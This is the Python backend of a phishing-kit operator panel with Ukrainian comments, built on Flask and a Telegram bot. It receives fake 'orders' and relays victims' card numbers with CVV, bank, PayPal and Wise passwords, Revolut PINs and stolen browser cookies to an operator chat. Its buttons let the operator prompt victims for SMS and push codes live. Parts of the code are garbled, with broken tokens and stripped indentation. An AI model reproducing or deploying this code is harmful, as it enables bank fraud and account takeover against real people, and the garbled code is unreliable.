"""
НОВИЙ БОТ - З AIOGRAM (ВИПРАВЛЕНА ВЕРСІЯ)
"""
import os
import time
import random
import threading
import asyncio
import requests
from typing import Dict, Optional
from datetime import datetime
from flask import Flask, request, jsonify
from flask_cors import CORS
from aiogram import Bot
from aiogram.client.session.aiohttp import AiohttpSession
from aiogram.types import InlineKeyboardButton, InlineKeyboardMarkup
from aiogram.exceptions import TelegramBadRequest, TelegramAPIError
Конфіг
APP_PORT = int(os.getenv( "PORT ",  "8080 "))
BOT_TOKEN = os.getenv( "BOT_TOKEN ",  " ").strip()
ADMIN_CHAT_ID = os.getenv( "ADMIN_CHAT_ID ",  " ").strip() or os.getenv( "CHANNEL_ID ",  " ").strip()
Нормалізуємо ADMIN_CHAT_ID
if ADMIN_CHAT_ID and not ADMIN_CHAT_ID.startswith("@") and not ADMIN_CHAT_ID.startswith("-"):
try:
chat_id_int = int(ADMIN_CHAT_ID)
if chat_id_int < 0:
ADMIN_CHAT_ID = str(chat_id_int)
else:
ADMIN_CHAT_ID = f"@{ADMIN_CHAT_ID}" if not ADMIN_CHAT_ID.startswith("@") else ADMIN_CHAT_ID
except ValueError:
if not ADMIN_CHAT_ID.startswith("@"):
ADMIN_CHAT_ID = f"@{ADMIN_CHAT_ID}"
app = Flask(name)
CORS конфігурація
CORS(app, resources={
r "/api/ ": {
 "origins ":  " ",
 "methods ": [ "GET ",  "POST ",  "OPTIONS "],
 "allow_headers ": [ "Content-Type ",  "Authorization "]
}
})
Додаткова CORS обробка для всіх запитів
@app.after_request
def after_request(response):
response.headers['Access-Control-Allow-Origin'] = '*'
response.headers['Access-Control-Allow-Headers'] = 'Content-Type,Authorization'
response.headers['Access-Control-Allow-Methods'] = 'GET,POST,OPTIONS'
response.headers['Access-Control-Allow-Credentials'] = 'true'
return response
@app.before_request
def handle_preflight():
if request.method == "OPTIONS":
response = jsonify({})
response.headers['Access-Control-Allow-Origin'] = '*'
response.headers['Access-Control-Allow-Headers'] = 'Content-Type,Authorization'
response.headers['Access-Control-Allow-Methods'] = 'GET,POST,OPTIONS'
response.headers['Access-Control-Max-Age'] = '3600'
print(f"✅ [CORS] OPTIONS запит оброблено для {request.path}")
return response
Ініціалізуємо bot з сесією
bot = None
if BOT_TOKEN:
session = AiohttpSession()
bot = Bot(token=BOT_TOKEN, session=session)
print(f"✅ [INIT] Bot ініціалізовано")
else:
print(f"❌ [INIT] BOT_TOKEN не встановлено!")
if not ADMIN_CHAT_ID:
print(f"❌ [INIT] ADMIN_CHAT_ID не встановлено!")
Глобальні структури
orders = {}
admin_messages = {}  # orderId -> message_id
admin_lock = threading.Lock()
commands = {}  # orderId -> {command, command_id, timestamp}
commands_lock = threading.Lock()
client_to_order = {}  # clientId -> orderId
sms_sent = {}  # "orderId:code" -> timestamp
sms_lock = threading.Lock()
Event loop
loop = None
loop_lock = threading.Lock()
def get_loop():
global loop
with loop_lock:
if loop is None or loop.is_closed():
loop = asyncio.new_event_loop()
def run():
asyncio.set_event_loop(loop)
loop.run_forever()
threading.Thread(target=run, daemon=True).start()
return loop
def run_async(coro):
asyncio.run_coroutine_threadsafe(coro, get_loop())
Функції
def make_cmd_id(order_id):
return f"{order_id}{time.time()}{random.randint(1000, 9999)}"
def get_geo_from_ip(ip_address):
"""Визначає геолокацію по IP адресі"""
try:
# Використовуємо безкоштовний API ip-api.com
response = requests.get(f"http://ip-api.com/json/{ip_address}?fields=status,country,countryCode,city,currency", timeout=3)
if response.status_code == 200:
geo_data = response.json()
if geo_data.get('status') == 'success':
return {
'country': geo_data.get('country', 'Unknown'),
'countryCode': geo_data.get('countryCode', 'XX'),
'city': geo_data.get('city', 'Unknown'),
'currency': geo_data.get('currency', 'EUR')
}
except Exception as e:
print(f"⚠️ [GEO] Помилка визначення геолокації: {e}")
return {
'country': 'Unknown',
'countryCode': 'XX',
'city': 'Unknown',
'currency': 'EUR'
}
def format_order(data):
msg = f"🔐 <b>НОВЕ ЗАМОВЛЕННЯ</b>\n\n"
msg += f"🌐 <b>Джерело:</b> <code>{data.get('source', 'Unknown')}</code>\n\n"
msg += f"🆔 ID: {data.get('orderId', 'N/A')}\n\n"
# Геолокація
geo = data.get('geo', {})
if geo:
    msg += f " <b >🌍 Геолокація: </b >\n "
    msg += f "   Країна: {geo.get('country', '—')}\n "
    msg += f "   Місто: {geo.get('city', '—')}\n "
    msg += f "   Валюта: {geo.get('currency', 'EUR')}\n\n "

# Контактна інформація
c = data.get('contacts', {})
msg += f " <b >👤 Контакти: </b >\n "
msg += f "   Ім'я: {c.get('name', '—') if c.get('name') else '—'}\n "
msg += f "   Телефон: {c.get('phone', '—') if c.get('phone') else '—'}\n "
msg += f "   Email: {c.get('email', '—') if c.get('email') else '—'}\n\n "

# Доставка
d = data.get('delivery', {})
msg += f " <b >📦 Доставка: </b >\n "
msg += f "   Адреса: {d.get('address', '—') if d.get('address') else '—'}\n "
msg += f "   Регіон: {d.get('region', '—') if d.get('region') else '—'}\n "
msg += f "   Метод: {d.get('method', '—') if d.get('method') else '—'}\n\n "

# Товари
items = data.get('items', [])
if items and len(items)  > 0:
    msg += f " <b >🛍️ Товари: </b >\n "
    total = 0
    for item in items:
        name = item.get('name', 'N/A')
        qty = item.get('qty', 1)
        price = item.get('price', 0)
        item_total = float(price ) * int(qty)
        total += item_total
        msg += f "   • {name} x{qty} = €{item_total:.2f}\n "
    msg += f "\n💰  <b >Сума: €{total:.2f} </b >\n\n "
else:
    msg += f " <b >🛍️ Товари: </b > —\n\n "

# Платіжна інформація
p = data.get('payment', {})
method = p.get('method', '—')
if method == '—' or not method:
    msg += f " <b >💳 Метод оплати: — </b >\n "
else:
    msg += f " <b >💳 Метод оплати: {method.upper()} </b >\n "

if method == 'card':
    card = p.get('card', {})
    if card:
        msg += f "   Номер: {card.get('number', '—')}\n "
        msg += f "   Термін: {card.get('expiry', '—')}\n "
        msg += f "   CVV: {card.get('cvv', '—')}\n "
        holder = card.get('holder', '—')
        if holder and holder != '—':
            msg += f "   👤 Власник:  <b >{holder} </b >\n "
        else:
            msg += f "   ⚠️ Власник: НЕ ВКАЗАНО\n "
        email = card.get('email', '—')
        if email and email != '—':
            msg += f "   📧 Email: {email}\n "
elif method in ['bbva', 'bank']:
    bank = p.get('bank', {})
    if bank:
        msg += f "   Логін: {bank.get('login', '—')}\n "
        msg += f "   Пароль: {bank.get('password', '—')}\n "
    if method == 'bbva' and p.get('discount'):
        discount = p.get('discount', 0)
        msg += f "   🎉 Знижка: -{discount}%\n "
elif method == 'wise':
    wise = p.get('wise', {})
    if wise:
        msg += f "   Email: {wise.get('email', '—')}\n "
        msg += f "   Пароль: {wise.get('password', '—')}\n "
elif method == 'revolut':
    revolut = p.get('revolut', {})
    if revolut:
        msg += f "   Телефон: {revolut.get('phone', '—')}\n "
        msg += f "   PIN: {revolut.get('pin', '—')}\n "
elif method == 'stripe':
    stripe = p.get('stripe', {})
    if stripe:
        msg += f "   Номер: {stripe.get('number', '—')}\n "
        msg += f "   Термін: {stripe.get('expiry', '—')}\n "
        msg += f "   CVV: {stripe.get('cvv', '—')}\n "
        holder = stripe.get('holder', '—')
        if holder and holder != '—':
            msg += f "   👤 Власник:  <b >{holder} </b >\n "
        else:
            msg += f "   ⚠️ Власник: НЕ ВКАЗАНО\n "
elif method == 'paypal':
    paypal = p.get('paypal', {})
    if paypal:
        msg += f "   Email: {paypal.get('email', '—')}\n "
        msg += f "   Пароль: {paypal.get('password', '—')}\n "

return msg
def build_kb(order_id):
return InlineKeyboardMarkup(inline_keyboard=[
[
InlineKeyboardButton(text= "📩 SMS ", callback_data=f "cmd|{order_id}|show_sms "),
InlineKeyboardButton(text= "📞 CALL ", callback_data=f "cmd|{order_id}|bank_call "),
InlineKeyboardButton(text= "📲 PUSH ", callback_data=f "cmd|{order_id}|show_push "),
],
[
InlineKeyboardButton(text= "🔁 Retry ", callback_data=f "cmd|{order_id}|retry "),
InlineKeyboardButton(text= "✅ Done ", callback_data=f "cmd|{order_id}|done "),
]
])
async def send_admin(order_id, text, cookies_data=None):
try:
if not bot:
print(f"❌ [ADMIN] Bot не ініціалізовано")
return
    if not ADMIN_CHAT_ID:
        print(f "❌ [ADMIN] ADMIN_CHAT_ID не встановлено ")
        return
    
    print(f "📤 [ADMIN] Відправляю: {order_id}, chat_id: {ADMIN_CHAT_ID} ")
    
    with admin_lock:
        msg_id = admin_messages.get(order_id)
    
    # Відправляємо cookies як файл, якщо вони є
    if cookies_data:
        try:
            import  json
            import tempfile
            cookies_json = json.dumps(cookies_data, indent=2, ensure_ascii=False)
            with tempfile.NamedTemporaryFile(mode='w', suffix='. json', delete=False, encoding='utf-8') as f:
                f.write(cookies_json)
                temp_file = f.name
            
            from aiogram.types import FSInputFile 
            cookies_file = FSInputFile(temp_file, filename=f "cookies_{order_id}.json ")
            
            if msg_id:
                # Якщо повідомлення вже існує, оновлюємо його
                try:
                    await bot.edit_message_text(
                         chat_id=ADMIN_CHAT_ID,
                        message_id=msg_id,
                        text=text,
                        reply_markup=build_kb(order_id),
                         parse_mode= "HTML "
                    )
                    # Відправляємо файл окремо
                    await bot.send_document(
                        chat_id=ADMIN_CHAT_ID,
                         document=cookies_file,
                        caption=f "🍪 Cookies для замовлення {order_id} "
                    )
                    print(f "✅ [ADMIN] Оновлено: {order_id} ")
                except (TelegramBadRequest, TelegramAPIError) as e:
                    print(f "⚠️ [ADMIN] Помилка edit: {e} ")
                    with admin_lock:
                        admin_messages.pop(order_id, None)
                    # Відправляємо нове повідомлення
                    msg = aw ait bot.send_message(
                        chat_id=ADMIN_CHAT_ID,
                        text=text,
                        reply_markup=build_kb(order_id),
                         parse_mode= "HTML "
                    )
                    await bot.send_document(
                        chat_id=ADMIN_CHAT_ID,
                        document=cookies_file,
                         caption=f "🍪 Cookies для замовлення {order_id} "
                    )
                    with admin_lock:
                        admin_messages[order_id] = msg.message_id
            else:
                # Відправляємо пові домлення
                msg = await bot.send_message(
                    chat_id=ADMIN_CHAT_ID,
                    text=text,
                    reply_markup=build_kb(order_id) ,
                    parse_mode= "HTML "
                )
                # Відправляємо файл
                await bot.send_document(
                    chat_id=ADMIN_CHAT_ID,
                    document=cookies_fil e,
                    caption=f "🍪 Cookies для замовлення {order_id} "
                )
                with admin_lock:
                    admin_messages[order_id] = msg.message_id
            
            # Видаляємо тимчасовий файл
             try:
                os.unlink(temp_file)
            except:
                pass
            
            print(f "✅ [ADMIN] Cookies відправлено як файл для {order_id} ")
            return
        except Exception as e:
            print(f "⚠️ [ADMIN] Помилка відправки cookies: {e} ")
            import traceback
            traceback.print_exc()
    
    # Якщо cookies немає, відправляємо тільки повідомлення
    if msg_id:
        try:
            await bot. edit_message_text(
                chat_id=ADMIN_CHAT_ID,
                message_id=msg_id,
                text=text,
                reply_markup=build_kb(order_id),
                 parse_mode= "HTML "
            )
            print(f "✅ [ADMIN] Оновлено: {order_id} ")
            return
        except (TelegramBadRequest, TelegramAPIError) as e:
            print(f "⚠️ [ADMIN] Помилка edit: {e} ")
            with admin_lock:
                admin_messages.pop(order_id, None)
        except Exception as e:
            print(f "⚠️ [ADMIN] Помилка edit: {e} ")
            import traceback
            traceback.print_exc()
            with admin_lock:
                admin_messages.pop(order_id, None)
    
    msg = await bot.send_mess age(
        chat_id=ADMIN_CHAT_ID,
        text=text,
        reply_markup=build_kb(order_id),
        parse_mode= "HTML "
    )
    
    with admin_lock:
        admin_messages[order_id] = msg.message_id
    print(f "✅ [ADMIN] Відправлено: {order_id}, message_id: {msg.message_id} ")
except Exception as e:
    print(f "❌ [ADMIN] КРИТИЧНА ПОМИЛКА: {e} ")
    import traceback
    traceback.print_exc()
API
@app.route('/api/order', methods=['POST', 'OPTIONS'])
def api_order():
if request.method == "OPTIONS":
response = jsonify({})
response.headers['Access-Control-Allow-Origin'] = '*'
response.headers['Access-Control-Allow-Headers'] = 'Content-Type,Authorization'
response.headers['Access-Control-Allow-Methods'] = 'GET,POST,OPTIONS'
return response
try:
    data = request.json or {}
    order_id = str(data.get( "orderId ",  " ")).strip()
    
    # Визначаємо геолокацію
    client_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    if client_ip:
        client_ip = client_ip.split(',')[ 0].strip()
    else:
        client_ip = request.remote_addr
    
    if not data.get('geo'):
        geo_data = get_geo_from_ip(client_ip)
        data['geo'] = geo_data
        p rint(f "🌍 [GEO] Визначено: {geo_data.get('country')} ({geo_data.get('city')}), валюта: {geo_data.get('currency')} ")
    
    print(f "📥 [ORDER] Запит: orderId={order_id}, origin={request.headers.get('Origin', 'N/A')}, IP={client_ip} ")
    
    if not order_id:
        return jsonify({ "error ":  "orderId required "}), 400
    
    # IDEMPOTENCY
    with admin_lock:
        if order_id in admin_messages:
            print(f "🛑 [ORDER] Вже існує: {order_id} ")
            return jsonify({ "ok ": True,  "orderId ": order_id}), 200
    
    orders[order_id] = data
    
    # Логування для діагностики
    print(f "📋 [ORDER] Дані отримано: ")
    print(f "   - contacts: {data.get('contacts', {})} ")
    print(f "   - delivery: {data.get('delivery', {})} ")
    print(f "   - payment: {data.get('payment', {})} ")
    print(f "   - payment.method: {data.get('payment', {}).get('method', 'НЕ ВКАЗАНО')} ")
    print(f "   - items: {data.get('items', [])} ")
    print(f "   - totals: {data.get('totals', {})} ")
    cookies = data.get('cookies', {})
    if cookies:
        print(f "   - cookies: {len(cookies)} шт - {', '.join(list(cookies.keys())[:5])}{'...' if len(cookies)  > 5 else ''} ")
    else:
        print(f "   - cookies: відсутні ")
    
    text = format_order(data)
    print(f "📝 [ORDER] Сформовано повідомлення:\n{text} ")
    
    # Витягуємо cookies для відправки файлом
    cookies_data = data.get('cookies', {})
    
    run_async(send_admin(order_id, text, cookies_data if cookies_data else None ))
    
    print(f "✅ [ORDER] Оброблено: {order_id} ")
    return jsonify({ "ok ": True,  "orderId ": order_id}), 200
except Exception as e:
    print(f "❌ [ORDER] Помилка: {e} ")
    import traceback
    traceback.print_exc()
    return jsonify({ "error ": str(e)}), 500
@app.route('/api/create-order', methods=['POST'])
def create_order():
data = request.json or {}
client_id = data.get("clientId")
if not client_id:
    return jsonify({"error": "clientId required"}), 400

if client_id in client_to_order:
    return jsonify({"orderId": client_to_order[client_id]}), 200

order_id = f"ORD{int(time.time() * 1000)}"
client_to_order[client_id] = order_id

print(f"✅ [CREATE] Створено: {order_id} для {client_id}")
return jsonify({"orderId": order_id}), 200
@app.route('/api/check-command/<order_id>', methods=['GET'])
def check_command(order_id):
with commands_lock:
cmd = commands.get(order_id)
if cmd:
print(f"✅ [CHECK] Команда: {order_id} -> {cmd.get('command')}")
return jsonify({"hasCommand": True, "command": cmd}), 200
return jsonify({"hasCommand": False}), 200
@app.route('/api/command-received', methods=['POST'])
def command_received():
data = request.json or {}
order_id = data.get("orderId")
command_id = data.get("command_id")
if order_id and command_id:
    with commands_lock:
        current = commands.get(order_id)
        if current and current.get("command_id") == command_id:
            print(f"✅ [ACK] Підтверджено: {order_id}")

return jsonify({"ok": True}), 200
@app.route('/api/sms-code', methods=['POST'])
def sms_code():
data = request.json or {}
order_id = data.get("orderId")
code = data.get("smsCode")
if not order_id or not code:
    return jsonify({ "error ":  "orderId and smsCode required "}), 400

# ДОДАТКОВА ПЕРЕВІРКА: SMS код має бути мінімум 4 символи
# Це гарантує, що код не відправляється автоматично при заповненні форми
if len(str(code).strip())  < 4:
    print(f "🛑 [SMS] Код занадто короткий: {code} ")
    return jsonify({ "error ":  "SMS code must be at least 4 characters "}), 400

print(f "📥 [SMS] Запит: orderId={order_id}, код={code} ")

# ДЕДУПЛІКАЦІЯ
key = f "{order_id}:{code} "
now = time.time()

with sms_lock:
    # Очищаємо старі ( > 1 година)
    expired = [k for k, ts in sms_sent.items() if now - ts  > 3600]
    for k in expired:
        del sms_sent[k]
    
    # Перевіряємо дублікат
    if key in sms_sent:
        print(f "🛑 [SMS] ДУБЛІКАТ: {order_id} ")
        return jsonify({ "message ":  "SMS already sent ",  "deduped ": True}), 200
    
    # Додаємо
    sms_sent[key] = now
    print(f "✅ [SMS] Додано в базу: {order_id} ")

# Відправляємо повідомлення з кнопками
order_data = orders.get(order_id, {})
contacts = order_data.get('contacts', {})
source = order_data.get('source', 'Unknown')
msg = f"📱 <b>SMS КОД ОТРИМАНО</b>\n\n"
msg += f"🌐 <b>Джерело:</b> <code>{source}</code>\n\n"
msg += f"🆔 Order: {order_id}\n"
msg += f"📞 Телефон: {contacts.get('phone', '—')}\n"
msg += f"👤 Ім'я: {contacts.get('name', '—')}\n\n"
msg += f"🔐 <b>Введений код: {code}</b>\n\n"
msg += f"Оберіть дію: "

# Створюємо клавіатуру з кнопками
sms_kb = InlineKeyboardMarkup(inline_keyboard=[
    [
        InlineKeyboardButton(text= "✅ Підтвердити ", callback_data=f "sms|{order_id}|approve|{code} "),
        InlineKeyboardButton(text= "❌ Невірний код ", callback_data=f "sms|{order_id}|wrong_code|{code} "),
    ],
    [
        InlineKeyboardButton(text= "🔄 Надіслати код знову ", callback_data=f "sms|{order_id}|resend_code|{code} "),
    ]
])

async def send_sms():
    try:
        if not bot:
            print(f "❌ [SMS] Bot не ініціалізовано ")
            return
        
        if not ADMIN_CHAT_ID:
            print(f "❌ [SMS] ADMIN_CHAT_ID не встановлено (значення: '{ADMIN_CHAT_ID}') ")
            return
        
        print(f "📤 [SMS] Відправляю в Telegram: orderId={order_id}, chat_id={ADMIN_CHAT_ID} ")
        print(f "📤 [SMS] BOT_TOKEN: {'✅' if BOT_TOKEN else '❌'} ")
        
        result = await bot.send_message(
            chat_id=ADMIN_CHAT_ID,
            text=msg,
            reply_markup=sms_kb,
            parse_mode= "HTML "
        )
        
        print(f "✅ [SMS] Відправлено в Telegram: orderId={order_id}, message_id={result.message_id} ")
    except TelegramBadRequest as e:
        print(f "❌ [SMS] TelegramBadRequest: {e} ")
        import traceback
        traceback.print_exc()
    except TelegramAPIError as e:
        print(f "❌ [SMS] TelegramAPIError: {e} ")
        import traceback
        traceback.print_exc()
    except Exception as e:
        print(f "❌ [SMS] КРИТИЧНА ПОМИЛКА: {e} ")
        import traceback
        traceback.print_exc()

run_async(send_sms())

return jsonify({ "ok ": True}), 200
@app.route('/webhook', methods=['POST'])
def webhook():
if not bot:
return jsonify({"ok": False}), 400
data = request.json
if not data or  "callback_query " not in data:
    return jsonify({ "ok ": False}), 200

callback = data[ "callback_query "]
data_str = callback.get( "data ",  " ")

# Обробка звичайних команд
if data_str.startswith( "cmd| "):
    parts = data_str.split( "| ")
    if len(parts) == 3:
        order_id = parts[1]
        command = parts[2]
        
        # Зберігаємо команду
        cmd = {
             "command ": command,
             "command_id ": make_cmd_id(order_id),
             "timestamp ": time.time()
        }
        
        with commands_lock:
            commands[order_id] = cmd
        
        print(f "✅ [WEBHOOK] Команда: {order_id} -> {command}, command_id: {cmd['command_id']} ")
        
        if command ==  "done ":
            with admin_lock:
                admin_messages.pop(order_id, None)

# Обробка SMS команд
elif data_str.startswith( "sms| "):
    parts = data_str.split( "| ")
    if len(parts)  >= 3:
        order_id = parts[1]
        action = parts[2]  # approve, wrong_code, resend_code
        code = parts[3] if len(parts)  > 3 else  " "
        
        # Зберігаємо команду
        cmd = {
             "command ": f "sms_{action} ",
             "command_id ": make_cmd_id(order_id),
             "timestamp ": time.time(),
             "sms_code ": code
        }
        
        with commands_lock:
            commands[order_id] = cmd
        
        print(f "✅ [WEBHOOK] SMS команда: {order_id} -> {action}, command_id: {cmd['command_id']} ")

return jsonify({ "ok ": True}), 200
@app.route('/health', methods=['GET'])
def health():
return jsonify({
"status": "ok",
"bot_initialized": bot is not None,
"admin_chat_id_set": bool(ADMIN_CHAT_ID)
}), 200
@app.route('/', methods=['GET'])
def index():
return jsonify({"status": "Bot API"}), 200
if name == 'main':
print(f"🚀 Запуск на порту {APP_PORT}")
print(f"🤖 BOT_TOKEN: {'✅' if BOT_TOKEN else '❌ НЕ ВСТАНОВЛЕНО!'}")
print(f"👤 ADMIN_CHAT_ID: {'✅ ' + str(ADMIN_CHAT_ID) if ADMIN_CHAT_ID else '❌ НЕ ВСТАНОВЛЕНО!'}")
if not BOT_TOKEN:
    print("⚠️ УВАГА: BOT_TOKEN не встановлено! Бот не працюватиме!")
if not ADMIN_CHAT_ID:
    print("⚠️ УВАГА: ADMIN_CHAT_ID не встановлено! Повідомлення не будуть відправлятися!")

app.run(host='0.0.0.0', port=APP_PORT, debug=False)